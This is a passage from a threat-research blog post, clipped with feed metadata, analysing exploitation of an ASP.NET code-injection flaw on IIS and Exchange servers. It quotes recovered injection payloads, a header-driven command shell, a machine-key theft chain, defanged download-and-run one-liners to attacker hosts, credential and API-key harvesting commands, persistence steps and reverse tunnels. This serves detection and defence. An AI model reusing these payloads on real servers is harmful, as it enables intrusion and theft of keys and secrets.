---
title: "NemesIIS: From One HTTP Request to Stolen Machine Keys"
source: https://www.sentinelone.com/blog/nemesiis-from-one-http-request-to-stolen-machine-keys/
source_host: www.sentinelone.com
clip_date: 2026-12-19T00:45:56+08:00
trace_id: aa72f0f8-d2a7-4198-b775-ea18ace971f1
content_hash: 44e946261f400f64b9d848ff13c5f72402cb4192ee4d21ac28717813ff1f4424
status: synced
tags: []
series: null
feed_source: SentinelOne Blog
ai_summary: null
ai_summary_style: null
images_status:
  total: 4
  succeeded: 4
  failed_urls: []
notion_page_id: 43a75244-d011-81ec-9122-cce237f69044
ioc:
  cves:
    - CVE-2026-105519
    - CVE-2026-142748
  cwes: []
  hashes: []
  domains:
    - 179.43.175.22.nip.io
    - filebin.net
    - github.com
  tools: []
  techniques: []
---

NemesIIS ([CVE-2026-142748](https://nvd.nist.gov/vuln/detail/cve-2026-142748)) is a code injection flaw in ASP.NET runtime compilation. One unauthenticated HTTP request is enough to get attacker-supplied Visual Basic compiled into a page and executed inside the IIS worker process, w3wp.exe, on a stock IIS install. Exploitation in the wild was reported the day after the fix was released.

This blog post is a detailed, technical companion to [Detecting NemesIIS Flaw: How SentinelOne Protects Against Unauthenticated Requests Running Code on IIS Servers](https://www.sentinelone.com/blog/detecting-nemesiis-flaw-how-sentinelone-protects-against-unauthenticated-requests-running-code-on-iis-servers/?utm_medium=direct&utm_content=blog). It follows an attack from the request to what comes after it.

We start with how the injection works, then take apart the compiled assemblies the exploit leaves on disk, including a thirteen-request chain that lifts ASP.NET machine keys from an Exchange server without spawning a command shell.

From there, we cover the command harness operators use and what they do with it: from staging payloads and stealing keys and secrets to dropping web shells, escalating to SYSTEM, and moving toward the domain. Remediation guidance and indicators of compromise can be found at the end of this post. Everything described in this blog is detected by SentinelOne, either statically or behaviorally. This includes all samples we analyzed, as well as the post-exploitation behavior listed therein.

## How the Exploit Works

NemesIIS is a code injection in ASP.NET runtime compilation. One crafted, unauthenticated HTTP request gets Visual Basic code compiled into a page and runs inside w3wp.exe.

### The request

-   Unicode quotation marks and line separators in the URL path (%E2%80%9C, %E2%80%9D, %EF%BC%82, %E2%80%A8).
-   The path is padded past 260 characters to reach a weaker traversal check.
-   Cookieless session tokens such as /(S(...))/ reach compressed.aspx files under Windows\\WinSxS, so a stock IIS install with ASP.NET enabled is exploitable, provided the site is on the same drive as the Windows directory.
-   No credentials are needed.

### The injection

1.  ASP.NET compiles the page and writes its virtual path into an #ExternalSource("<virtual path>", <line>) directive in the generated VB source.
2.  The crafted path closes that directive and adds a line break. CR, LF, U+2028 and U+2029 all count as line breaks for the VB compiler.
3.  The injected VB ends the current method and adds its own code, either in a Shared Sub New (a static constructor) or inline. In the samples we recovered it sets a response header, runs a command through WScript.Shell or reads machine key material.
4.  When ASP.NET loads the page, the injected code runs inside w3wp.exe as the application pool identity (usually IIS APPPOOL\\DefaultAppPool on a stock site; Exchange application pools run as LocalSystem), so every command that follows is a child of w3wp.exe.
5.  The compiled assembly stays in Temporary ASP.NET Files.

### Affected versions

-   Vulnerable: ASP.NET on.NET Framework 3.5 and 4.6.2 through 4.8.1, where the application uses runtime compilation. The exploit route documented by VulnCheck also needs legacy path handling, which is on when httpRuntime targetFramework is missing or set to 4.6.1 or lower.
-   Operating systems: Windows 10, Windows 11 and Windows Server 2016 through 2025. Windows Server 2012 and 2012 R2 are out of support and not in Microsoft's advisory, but Searchlight Cyber reports 2012 as vulnerable and we see exploitation on 2012 R2 hosts, for which Microsoft lists no fix.
-   Exploitable by default: stock IIS (with ASP.NET enabled) and stock WSUS installs. We also see Exchange OWA (/Owa/popout.aspx) and RD Web Access application pools targeted.
-   Not affected:.NET 5 and later, and.NET Core.
-   Timeline: reported December 2 by Searchlight Cyber and OpenAI; fixed December 8, 2026. A separate IIS flaw, CVE-2026-105519, was fixed out of band on December 10 and needs its own patch.

## Compiled Exploit Assemblies

Each successful request leaves a compiled page assembly in Temporary ASP.NET Files. The ones we analysed are PE32 (AnyCPU).NET 4 DLLs of 8.7 to 15.4 KB, named App_Web\_<page>.aspx.<hash>.<random>.dll. The PE timestamp is the compile time on the victim, so each file dates one exploit request.

### The injected path inside the binary

The injected path survives twice in every assembly. The user-string heap holds it verbatim, U+2028 separators included, as the argument to set_AppRelativeVirtualPath. ASP.NET also derives the page class name from the path, lowercased with other characters replaced by underscores, so every sample has a class named after its payload. For example, the name \_\__1\_\__if_p_0_end_sub_shared_sub_new\_...\_default_aspx is a static signal that does not depend on the payload. With U+2028 shown as line breaks, the stock IIS variant decodes to:

`~/:",1)   #If P=0   End Sub   Shared Sub New   Dim r=HttpContext.Current.Response   r.Headers("X-Marker")="<marker>"   r.End   End Sub   Sub R(__ctrl)   #Const P=1   #EndIf   '/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_<version>_none_<hash>/default.aspx`

The compiled IL bears this out: \__BuildControlTree is left empty, the payload sits in the static constructor (.cctor) and the rest of the original method body lands in R. In source terms, ",1) closes the #ExternalSource directive ASP.NET opened; End Sub closes the enclosing method; Shared Sub New adds a static constructor; Sub R(\__ctrl) opens a method that absorbs the rest of the original body; and the trailing apostrophe comments out the traversal part of the path. The #If P=0... #Const P=1... #EndIf pair looks like a compile-once guard. If the path is written into the generated source more than once, as the guard implies, the first copy compiles (an undefined conditional constant evaluates to 0) and sets P=1, and every later copy is dead code.

A static constructor runs once per compiled type, so each new command needs a new path and a new compile. Command shells built within seconds of each other differ only in a six-hex path prefix, which fits that.

### Payload families

The samples fall into the following three families:

X-Marker probe: The variant shown above. It sets an X-Marker response header to a marker value (12 random letters in most samples) and ends the response, creating no process and writing no file. Some samples carry markers beginning with openvasvt, which points to the OpenVAS vulnerability scanner, so part of the probe volume is likely scanning rather than operator activity. The WinSxS component directory must be named exactly. We saw x86 versions 4.0.9696.16561, 4.0.14305.0, 4.0.15744.161 and 4.0.15806.0 and amd64 4.0.15912.0, and the same marker compiled against two versions two seconds apart, which suggests tools spray candidate versions.

X-Cmd shell: The same wrapper with a different constructor body, which takes a command from a request header and returns its output:

`~/:",1)   #If P=0   End Sub   Shared Sub New   Dim c=HttpContext.Current   Dim r=c.Response   Dim o=CreateObject("WScript.Shell").Exec(c.Request.Headers("X-Cmd"))   r.Write(o.StdOut.ReadAll())   r.Flush   r.End   End Sub   Sub R(__ctrl)   #Const P=1   #EndIf   '<6 hex>/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_<version>_none_<hash>/default.aspx`

The calls are late-bound, so the metadata shows Interaction.CreateObject and NewLateBinding.LateGet with the strings Exec, StdOut and ReadAll. None of the samples we analyzed are called Process.Start.

Exchange OWA machineKey chain: Targets /Owa/popout.aspx and runs entirely inside w3wp.exe. It is the most capable of the three and is covered next.

### Exchange OWA machineKey chain

Thirteen assemblies were compiled in 21 seconds, about one request every two seconds. Each request sets ETag: e89157c758888337 as its success marker, and state is carried between requests in HttpRuntime.Cache under keys with that prefix (shown as K below). In order, there is one statement per request:

`Cache("Kt")=GetType(System.Web.Configuration.MachineKeySection)   Cache("Km")=Cache("Kt").GetMethod("GetApplicationConfig",40)   Cache("Kc")=Cache("Km").Invoke(Nothing,New Object(){})   Response.Write(Cache("Kc").ValidationKey)   Response.Write(Cache("Kc").Validation.ToString())   Response.Write(Cache("Kc").DecryptionKey)   Response.Write(Cache("Kc").Decryption.ToString())   Response.Write(Cache("Kc").CompatibilityMode.ToString())   Response.Write(StringComparer.InvariantCultureIgnoreCase.GetHashCode(HttpRuntime.AppDomainAppVirtualPath).ToString("X8")) ... (HttpRuntime.AppDomainAppId)   Response.BinaryWrite(GetType(HttpRuntime).GetField("s_autogenKeys",40).GetValue(Nothing))   Response.Write(Web.Security.MachineKey.Encode(New Byte(){222,173,190,239},2))   Response.Write(Web.Security.MachineKey.Encode(New Byte(){222,173,190,239},1))   Response.Write(String.Join(Chr(124),Array.ConvertAll(System.Diagnostics.Process.GetProcesses(),Function(p) p.ProcessName)))`

The chain appears designed to collect what an attacker needs to rebuild the keys offline, even when they are auto-generated and isolated per application: the raw auto-generated buffer, the two hash modifiers used by IsolateApps and IsolateByAppId, the algorithms and the compatibility mode. The two MachineKey.Encode calls over DE AD BE EF give known outputs to check the reconstruction against. The last request lists running processes without spawning tasklist.

The wrapper differs from the stock IIS one. The guard is inverted (#If Nq / #Else), the payload runs inline instead of in a static constructor, and stub types are declared so the rest of the generated page still compiles:

`~/X",1)   #End ExternalSource   #If Nq   #Else   Response.Write(HttpRuntime.Cache("e89157c758888337c").ValidationKey)   Response.Headers("ETag")="e89157c758888337"   Response.End()   End Sub   #Const Nq = True   Interface Z1   #ExternalSource("t/X",1)   #End ExternalSource   Property Profile() As System.Web.Profile.DefaultProfile   Property ApplicationInstance() As ASP.global_asax   End Interface   ReadOnly Property Context() As Z1   Get   Return Nothing   End Get   End Property   Class ASP   #ExternalSource("t/X",1)   #End ExternalSource   Class global_asax   End Class   End Class   Private Sub R3(ByVal __ctrl As System.Web.UI.Control)   #End If   #ExternalSource("BBBBBBBB/... /... /... /... /... /Owa/popout.aspx`

The #ExternalSource("t/X",1) / #End ExternalSource pairs do nothing in VB. They appear at varying positions, each contributes one slash to the URL, and the longest path segment is between 241 and 248 characters in every sample from the chain. That is consistent with packing payload text against the HTTP.sys per-segment limit (UrlSegmentMaxLength, 260 characters by default).

As nothing in this chain creates a child process, detections keyed on children of w3wp.exe do not see it. The remaining evidence is the compiled assembly and the vbc.exe compiled under w3wp.exe.

## Execution harness

Most commands arrive in a wrapper that writes stdout and stderr to %TEMP% and appends a sentinel, so the operator can poll for completion and read the output back:

`"cmd" /c (<command>) > %TEMP%\o 2> %TEMP%\e & echo NEMESIIS-END>>%TEMP%\o`

Variants use per-run file names and sentinels:

`... > %TEMP%\oa201b3d3 2> %TEMP%\oa201b3d3e & echo NEMESIIS-END:a201b3d3>>%TEMP%\oa201b3d3   ... > %TEMP%\o 2> %TEMP%\e & echo NemesIISEND-9c1f>>%TEMP%\o   ... & echo NEMESIIS-EOF-81f3ac69>>%TEMP%\o   ... >> %TEMP%\o 2>> %TEMP%\e & echo ENDNMSS >> %TEMP%\o`

Validation commands are simpler and write to a fixed temp file:

`cmd.exe /c echo NEMESIIS-^CHK & whoami & hostname   "C:\Windows\System32\cmd.exe" /c whoami > c:\windows\temp\KB2345.tmp   cmd /c whoami > C:\Windows\Temp\nmsnuc77.txt 2>&1   "C:\Windows\System32\cmd.exe" /c set /a 3252+9484 > C:\Temp\o_x404xy.txt 2>&1`

The arithmetic canary (set /a with random operands) confirms execution by checking for a known result. The caret in NEMESIIS-^CHK is consumed by cmd.exe, so the command line never contains NEMESIIS-CHK while the output does, a cheap way to dodge naive string matching. The spread of sentinels (NEMESIIS-END, NemesIISEND-9c1f, NEMESIIS-EOF-<hex>, ENDNMSS, \__NEMESIIS_END\_\_, plus leading tags such as NEMESIIS-HIT and NEMESIIS-EXEC:<hex>) points to several toolkits, or forks of a common one, rather than a single operator.

## Post-exploitation tradecraft

Activity falls into two groups. The first is mass validation: operators confirm code execution with whoami, hostname and simple math checks, often writing the output to a temp file. This is most of the volume and looks automated.

The second is a smaller set of hands-on operators who follow a consistent playbook once they have a shell under w3wp.exe. They pull payloads with certutil, curl or PowerShell, then steal the IIS machineKey and hunt for connection strings, cloud keys and private keys. The machineKey matters because it can give access that outlives the web shell.

Some operators then kill security tooling, install a remote agent and set Run keys and scheduled tasks. We also see tunnelling into internal AD ports, a reverse shell and AnyDesk, which points to movement beyond the web server.

### Payload staging (T1105)

Operators use living-off-the-land (LotL) binaries with fallbacks and explicit status markers:

`certutil -urlcache -f "hxxp://182[.]255[.]88[.]100/install-1.bat" "%TEMP%\i.bat" >nul & if not exist "%TEMP%\i.bat" powershell -nop -w hidden -c "(New-Object Net.WebClient).DownloadFile('hxxp://182[.]255[.]88[.]100/install-1.bat','%TEMP%\i.bat')" >nul & if exist "%TEMP%\i.bat" (echo NEMESIIS-DL:OK & "%TEMP%\i.bat" & echo NEMESIIS-RUN:OK) else (echo NEMESIIS-DL:FAIL)`

The most common single pattern is a UTF-16LE base64 -EncodedCommand that decodes to:

`[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; IEX(New-Object Net.WebClient).DownloadString('hxxp://45[.]86[.]68[.]64/1.ps1')`

Other delivery methods: curl with a renamed output (FinalNimAgent.exe saved and run as iis2.exe); Invoke-WebRequest saving msedge.exe as C:\\Windows\\Temp\\svchost.exe; a DLL served with a.png extension and run with rundll32 (runtime.png saved as C:\\Users\\Public\\Libraries\\runtime.dll, export OAA7BD); and FTP scripted through ftp.exe -n -s:<script>.

Other chains lean on public file hosts and tunnels: a file with a.dll extension from files\[.\]catbox\[.\]moe saved and run as C:\\Windows\\Temp\\svchost.exe; payloads from pomf2\[.\]lain\[.\]la with a fallback to Pinggy tunnels (\*.run.pinggy-free\[.\]link); n.exe pulled from a raw IP and run as zsvc.exe; and agents installed with bi.exe --install --self-delete and winint.exe.

Where outbound HTTP is blocked, operators push binaries through the command channel itself. The PE is split into base64 chunks, each appended with echo|set /p= (which writes without a trailing newline), then reassembled and decoded:

`cmd /c (echo|set /p=TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAA...)>>"%TEMP%\cve.exe_0.b64"`

We saw this used for a custom remote access and lateral movement agent (101 chunks), GodPotato (13 chunks) and a loader (3 chunks). Scripts are delivered the same way in numbered parts (h150_p00.b64, h150_p01.b64 and so on) and decoded with certutil -decode or \[Convert\]::FromBase64String.

One cluster stages its scripts on a shared file bin named for the campaign:

`One cluster stages its scripts on a shared file bin named for the campaign:   powershell -nop -c "[Net.ServicePointManager]::SecurityProtocol=3072; iwr 'hxxps://filebin[.]net/nemesiis2026/r-03.ps1?download=1' -UserAgent 'curl/8.5.0' -OutFile C:\Windows\Temp\p.ps1 -UseBasicParsing; Start-Process powershell -ArgumentList '-nop','-w','hidden','-ep','bypass','-File','C:\Windows\Temp\p.ps1'; Start-Sleep -Seconds 8; dir C:\Windows\Temp\hdbnljaf*"`

The bin held more than two dozen scripts named <letter>-<nn>.ps1. The request spoofs curl as its user agent, and the trailing dir checks that the script dropped its payload.

### Encrypted staging bundle (T1027, T1574.001)

The most elaborate staging we saw arrived as a PowerShell one-liner launched directly by w3wp.exe, with no cmd wrapper. It downloads an encrypted bundle from a pre-signed S3-style URL on t3\[.\]storage\[.\]dev (bucket nemesiis-f62f6eb1e096c9ef, object bundles/nemesIIS-<16 hex>.enc), verifies it and decrypts it in memory (condensed, key removed):

`function D($b,$k){     if($b.Length -lt 54 -or [Text.Encoding]::ASCII.GetString($b,0,5) -ne 'NEMB1'){throw 'bundle format'}     $n=$b.Length-32     $h=New-Object Security.Cryptography.HMACSHA256; $h.Key=$k     $t=$h.ComputeHash($b,0,$n)     for($i=0;$i -lt 32;$i++){ if($t[$i] -ne $b[$n+$i]){throw 'bundle hmac'} }     $iv=New-Object byte[] 16; [Array]::Copy($b,5,$iv,0,16)     $a=New-Object Security.Cryptography.AesManaged; $a.Key=$k; $a.IV=$iv     return ,$a.CreateDecryptor().TransformFinalBlock($b,21,$n-21)   }`

The container is the magic NEMB1, a 16-byte IV, AES-CBC ciphertext and a trailing HMAC-SHA256, with one 32-byte key from the command line used for both. The plaintext is a ZIP, and the script carries its own ZIP local-header parser (stored and deflate entries only) instead of calling Expand-Archive. It then unpacks an HP diagnostics binary with three DLLs beside it, which looks like a sideload set:

`$d='C:\Windows\TEMP\nem-rat-staging-<32 hex>'   foreach($n in @('hpdiags.exe','libxml2.dll','msvcp110.dll','msvcr110.dll')){Z $p ('hpdiags/'+$n) (Join-Path $d $n)}   Write-Output 'NEMESIIS-BUNDLE-PAYLOAD-READY'`

The raw bundle is kept beside it as nem-rat-bundle-<32 hex>.enc. Earlier steps print NEMESIIS-DOWNLOAD-TRANSPORT-OK and NEMESIIS-BUNDLE-DECRYPT-OK, and the run ends with NEMESIIS-END:<16 hex>. The same server was triaged first with NEMESIIS-CPU=%NUMBER_OF_PROCESSORS% and NEMESIIS-WHO=.

### Suspected DLL sideloading (T1574.001)

Several chains copy a legitimate signed binary to a user-writable folder and plant a DLL beside it:

`"cmd" /c (copy C:\Windows\System32\AppVShNotify.exe C:\Users\Public\Music\AppVShNotify.exe)`

Observed pairings include AppVShNotify.exe with sspicli.dll in C:\\Users\\Public\\Music, gswin64c.exe with gsdll64.dll, psl.exe with libpsl-5.dll in C:\\ProgramData, and JRService.exe with JRTools.dll in C:\\Users\\Public\\Downloads.

### ASP.NET machineKey theft (T1552.001)

The machineKey is the most valuable secret on an IIS server. With the validation and decryption keys an attacker can forge ViewState and authentication tickets, and can regain code execution through ViewState deserialization after the original flaw is patched. We saw several collection methods. The first reads key material through reflection from a PowerShell process, which is meant to also recover auto-generated keys that never appear in web.config:

`Add-Type -AssemblyName System.Web; $k=[System.Web.Configuration.WebConfigurationManager]::GetSection('system.web/machineKey'); $t=$k.GetType(); $f=[System.Reflection.BindingFlags]'NonPublic,Instance'; $v=$t.GetProperty('ValidationKeyInternal',$f).GetValue($k,$null); $d=$t.GetProperty('DecryptionKeyInternal',$f).GetValue($k,$null); 'validationKey=' + (($v|%{$_.ToString('X2')}) -join ''); ...`

Two others use built-in tooling. The AutoGenKeys registry values are DPAPI-protected, so that query alone does not yield usable keys:

`C:\Windows\System32\inetsrv\appcmd.exe list config /section:system.web/machineKey   reg query "HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys" /s`

One operator also fetched a dedicated staging script, machinekey-native-stage.ps1 with a native-fallback parameter, from hxxp://149\[.\]56\[.\]17\[.\]168:8384.

Another never touches a command line. On an Exchange server the operator reads the same key material, including auto-generated keys, through injected page code running inside w3wp.exe. See Exchange OWA machineKey chain under Compiled exploit assemblies.

### Secret and API key harvesting (T1552.001, T1552.004)

`findstr /si /i /m "connectionString AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY machineKey EncryptionKey DecryptionKey DATABASE_URL" C:\inetpub\wwwroot\*   dir /b /s C:\Users\id_rsa C:\Users\id_ed25519 C:\Users\authorized_keys C:\Users\credentials C:\Users\accessKeys.csv C:\Users\*.ppk C:\Users\*.pem C:\Users\*.pfx ...`

A time-boxed PowerShell harvester (14 second deadline) dumps environment variables matching KEY, TOKEN, SECRET, PASS, OPENAI, ANTHROPIC, CLAUDE, DEEPSEEK, DASHSCOPE, GEMINI, HUGGING, HF\_ and AWS. It then walks web and backup roots to depth 4 for configuration files (web.config, appsettings\*.json,.env, wp-config.php), key material (id_rsa,.pfx,.p12,.kdbx,.ppk,.ovpn), backups and databases (.bak,.sql,.mdf,.sqlite) and cryptocurrency wallets (wallet.dat, UTC--\*), skipping system folders and node_modules. The explicit targeting of LLM provider keys is notable. A second, chunk-delivered family (h150, s150) enumerates environment variables and the gcloud and AWS CLI profile folders under AppData\\Roaming.

Other operators ran scripted batches that read cloud, source-control and Windows credentials directly:.aws\\credentials for every user profile and for the SYSTEM profile,.git-credentials, cmdkey /list, applicationHost.config and %APP_POOL_CONFIG%, the framework web.config, and.env, appsettings\*.json, secrets.json, \*.config.bak and \*.config.old files under C:\\inetpub. Some also read Kubernetes, Azure CLI and gcloud credential files from the SYSTEM profile.

Some batches go after AI coding assistants and LLM services specifically. They search web roots for Claude/Anthropic session and OAuth tokens (sk-ant-sid, sk-ant-oat, sessionKeyV3, claudeAiOauth), read accessToken and refreshToken from %USERPROFILE%\\.claude\\.credentials.json, and grep JavaScript, source map and HTML files for API-key prefixes: Google AIza and GOCSPX, OpenAI sk-, Groq gsk\_, xAI xai- and OpenRouter sk-or-.

### Configuration exfiltration over the command channel (T1005)

One widely used script needs no outbound connection at all: file contents come back in the HTTP response through the harness. It builds its list of roots from fixed paths plus every physicalPath in applicationHost.config, and the Mail Enable and Plesk backup folders show that shared-hosting servers are an explicit target (condensed):

`$T=[char]9;$skip=0;$take=40;$M=131072;$d=@()   $R=('C:\inetpub\wwwroot;...;'+$env:windir+'\System32\inetsrv\config;C:\Program Files (x86)\Mail Enable\Config;C:\Program Files (x86)\Plesk\MySQL\Backup;C:\inetpub\history') -split ';'   if(Test-Path $p){$R+=(Select-String -Path $p -Pattern 'physicalPath="([^"]+)"' -AllMatches).Matches|%{$_.Groups[1].Value}}   ... ?{($_.Length -le $M) -and ($_.Name -match '(?i)\.(config|json|xml|ini|yml|yaml|udl|inc|php|asa|asax|sql|bak|old|ps1|bat|cmd|publishsettings)$|^(web|app)\.config$|^AUTH\.|\.pubxml|^\.env')}|Select-Object -First 2000   $d+=('@@D'+$T+[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($f.FullName))+$T+[Convert]::ToBase64String($b))   [Console]::Out.Write(('@@END'+$T+$skip+$T+$sent+$T+$tot+[char]10))`

Files up to 128 KB are returned 40 at a time, and the operator re-sends the script with $skip set to 40, 80 and so on until @@END reports the total. Read errors come back as @@E. The first page also carries SPECIAL:ENV (all environment variables) and SPECIAL:SERVICES (service names, accounts and paths).

### Database access (T1005)

On at least one server, operators used credentials taken from application configuration to run sqlcmd against a back-end database. They first counted and sampled rows from each table, then exported every user table to a folder under C:\\Windows\\Temp with a JSONL manifest, launched as a hidden, detached PowerShell process.

### Web shells (T1505.003)

The descriptions below are based on a redacted shell source.

-   Keyed command shell. Compares a request parameter with a hardcoded key and returns a bare HTTP 404 on mismatch, so unauthenticated probing sees nothing. Takes the command from a query parameter or, if absent, the raw POST body. Dropped under random eight-letter names in the web root.
-   Header-keyed shell. Authenticates on an X-K request header and reads the command from X-C, falling back to a parameter. Dropped as iisstart.aspx to blend with the default IIS page.
-   File manager (fm\_<hex>.aspx). Browse, edit, upload, rename and delete over HTTP, keyed by a per-drop password. Written to the web root, aspnet_client and.well-known.
-   FrontPage-style names. \_vti\_<hex>.aspx under application subfolders, imitating FrontPage Server Extensions artifacts.
-   Chunk uploader. Resolves the file API by string concatenation, System.Type.GetType("System"+".IO"+".File"), and calls AppendAllText through reflection, avoiding the literal type name. Used to assemble larger shells piece by piece.
-   Unauthenticated shells. Minimal cmd.exe wrappers, plus a variant that base64-decodes the p parameter and runs it.

Shells are written with \[IO.File\]::WriteAllBytes from an inline base64 string, or by echoing base64 into a.b64 file, decoding it with certutil -decode and deleting the intermediate file. Another family is pulled with curl -L -o C:\\inetpub\\wwwroot\\Core_v<digits>.aspx.

### Privilege escalation (T1134.001, T1068)

Operators check for SeImpersonatePrivilege, which IIS application pool identities hold:

`hostname & whoami & whoami /priv | findstr /i "SeImpersonate" & echo ---OS--- & ver`

They then use GodPotato (seen as AOC-GodPotato-NET4.exe and gp.exe) to reach SYSTEM. One cluster also wrote a CLSID-to-service lookup table (BITS, ShellHWDetection, wisvc, CscService, AppReadiness, netman and others) to disk, consistent with choosing a DCOM server for potato-style abuse, and ran a recon script that dumps the configuration and security descriptor of the WSusCertServer service and enumerates WSUS binaries.

Operators also tried other SeImpersonate tools: a JuicyPotato-style binary run with a DCOM CLSID (pjp<n>.exe -c {CLSID} -p cmd.exe), PrintSpoofer (pspool.exe), numbered GodPotato builds (pgod<n>.exe) and lpe2019.exe, each writing whoami output to a temp file to confirm SYSTEM. One operator downloaded the public EfsPotato C# source and renamed its namespace, class and banner strings on the host before use. Another used GodPotato to save the SAM and SECURITY registry hives to C:\\Windows\\Temp.

Before choosing a coercion primitive, one operator checks which RPC named pipes are present:

`Get-ChildItem \\.\pipe\ | Where-Object { $_.Name -match 'efsrpc|lsarpc|spoolss|netdfs' } | Select-Object -ExpandProperty Name`

A larger modular toolkit combines potato-style escalation with machineKey collection. Its files in C:\\Windows\\Temp include GoEfsPotato-admin.exe, york-potato.bin, SigmaPotato.bin, deadpotato.bin, PrintNotifyCustom.cs, machinekey-efs.bin, machinekey-spool-\*, machinekey-native-\* and machinekeys.json, with \*-stage.ok and \*-stage.err state files. It also deletes its artifacts and then proves the clean-up, recording EXISTS:n or MISSING:n for each file in a log named rdweb-clean-observe:

`cmd.exe /d /c echo. > "C:\Windows\Temp\rdweb-clean-observe-<12 hex>-<timestamp>.txt" & if exist "C:\Windows\Temp\york-potato.bin" (echo EXISTS:0>>"...") else (echo MISSING:0>>"...") & if exist "C:\Windows\Temp\machinekey-efs.bin" (echo EXISTS:1>>"...") else (echo MISSING:1>>"...") & ...`

### Leaving the w3wp process tree (T1047, T1620)

Everything above runs as a child of w3wp.exe, which is where defenders look. Some operators step out of that tree. One tried both Start-Process and WMI process creation. The WMI form would start the payload under WmiPrvSE.exe rather than w3wp.exe:

`$r=([wmiclass]'Win32_Process').Create('powershell -NoProfile -WindowStyle Hidden -EncodedCommand <base64>');Write-Output ('RC='+$r.ReturnValue+' PID='+$r.ProcessId)`

Another pulls GodPotato from the project's GitHub release page, writes it to disk and loads it reflectively inside powershell.exe, so it never runs as its own process:

`$f='C:\Users\Public\' + [guid]::NewGuid().ToString().Substring(0,6) + '.exe'   Invoke-WebRequest -Uri 'hxxps://github[.]com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe' -OutFile $f -UseBasicParsing -TimeoutSec 45   $asm=[Reflection.Assembly]::Load([byte[]]([IO.File]::ReadAllBytes($f)))   $a=[string[]]@('-cmd','powershell -nop -w hidden -enc <base64>')   $asm.EntryPoint.Invoke($null, @(,$a))`

### Defense evasion and persistence (T1562.001, T1547.001, T1053.005)

One chain, delivered as an -EncodedCommand, runs end to end (condensed):

`iwr 'hxxps://179[.]43[.]175[.]22[.]nip[.]io/dl/avkiller_2d.zip' -OutFile (Join-Path $d 'a.zip')   Expand-Archive ...; Start-Process (Join-Path $d 'zoom.exe') -WindowStyle Hidden   Start-Sleep -Seconds 60   iwr 'hxxps://179[.]43[.]175[.]22[.]nip[.]io/dl/v8agent.exe' -OutFile 'C:\ProgramData\winsvc.exe'   Set-ItemProperty <HKCU and HKLM>\Software\Microsoft\Windows\CurrentVersion\Run -Name WinComponent -Value $f   <CommonStartup>\WinComponent.lnk -> $f   schtasks /create /tn WinComponent /tr $f /sc onlogon /f   schtasks /create /tn WinUpdate /tr $f /sc onstart /ru SYSTEM /rl HIGHEST /f   schtasks /create /tn WinWatchdog /tr $f /sc minute /mo 5 /f`

The 60 second sleep gives the AV killer time to act before the agent lands. The script reports each step with ARTEX-P5-\* status strings (RUN, LNK, DONE, FILE, SIZE, PROC, NET), which carry the name of the ARTEX AI-assisted pentest framework SentinelOne has reported being abused in this campaign, and finishes by checking that the agent is running and has TCP connections. nip.io is a wildcard DNS service that resolves a hostname to the IP embedded in it, which gives the operator a TLS-capable name for a bare IP.

One cluster closes the door behind it. We saw a PowerShell script tagged NEMGUARD staged on compromised servers. It exploits the server from the inside: it requests the flaw on the host's own addresses and, where the exploit still works, sends a second injected page that uses reflection to set the runtime's cached UseLegacyPathHandling switch to false, which closes the exploit route in memory until the application restarts. It re-tests every five minutes, prints a NEMGUARD-HEARTBEAT line and uses the user agent nemesiis-local-guard. We cannot tell whether this is an operator locking out rivals or an unsanctioned attempt at mitigation.

### Monetisation (T1496)

Cryptomining appears in several forms: an XMRig build as C:\\ProgramData\\netsrv.exe; a miner DLL (wdcache.dll) delivered as a gzip and base64 blob and expanded in place; and m63.exe downloaded as zz.exe, followed by a check for a conhost.exe child running from Temp to confirm the miner started.

### Discovery, command and control, and lateral movement (T1482, T1049, T1572, T1219, T1041)

`echo NM=%COMPUTERNAME% U=%USERDOMAIN% & reg query "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters" | findstr /i "domain nv" & nltest /dsgetdc:%USERDOMAIN% & sc query ntds | findstr /i "STATE" & net user /domain >nul 2>&1 && echo DOMQ=OK   netstat -ano -p tcp | findstr LISTENING   nltest /domain_trusts   C:\ProgramData\ag834_chisel.exe client 194[.]165[.]16[.]156:18443 R:... (reverse forwards to internal 389, 88, 636, 3268, 445)`

The sc query ntds check tells the operator whether the web server is itself a domain controller. The Chisel client exposes LDAP, Kerberos, LDAPS, the global catalog and SMB on the internal network to the operator. Other channels we observed include a PowerShell TcpClient reverse shell (rb.ps1) to 129\[.\]226\[.\]91\[.\]205:8081, a raw TCP reverse shell to 82\[.\]158\[.\]201\[.\]28:4541, AnyDesk from hxxp://185\[.\]163\[.\]204\[.\]100/AnyDeskSetup.exe, a Nim-based agent (FinalNimAgent.exe), and whoami output base64-encoded and POSTed with Invoke-RestMethod to hxxp://164\[.\]90\[.\]129\[.\]155/.

We also saw a relay-style channel. The first command prints NEMESIIS-HIT, fetches boot.ps1.txt from /c2.ashx?op=getbuild with an X-C2-Key header and runs it with -Parent and -Src arguments naming the server it came from. The same path was served from many addresses, which suggests compromised hosts serve the next hop, though we have not recovered the script to confirm it.

A PowerShell implant that calls itself BackHole Beacon v2 disables AMSI, speaks raw HTTP over TcpClient with an XOR routine and carries its own SOCKS5 listener. Its server is the IP that hosts the AnyDesk installer above. One operator also tested an HttpListener on hxxp://+:80/Temporary_Listen_Addresses/, a default HTTP.sys reservation any user can bind, which would let the application pool identity serve its own endpoint on port 80 beside IIS.

### Domain triage, local accounts and mass deployment (T1087.002, T1136.001)

Some operators size the domain before any lateral movement. A short script checks the current token for privileged groups and counts directory objects over ADSI (condensed):

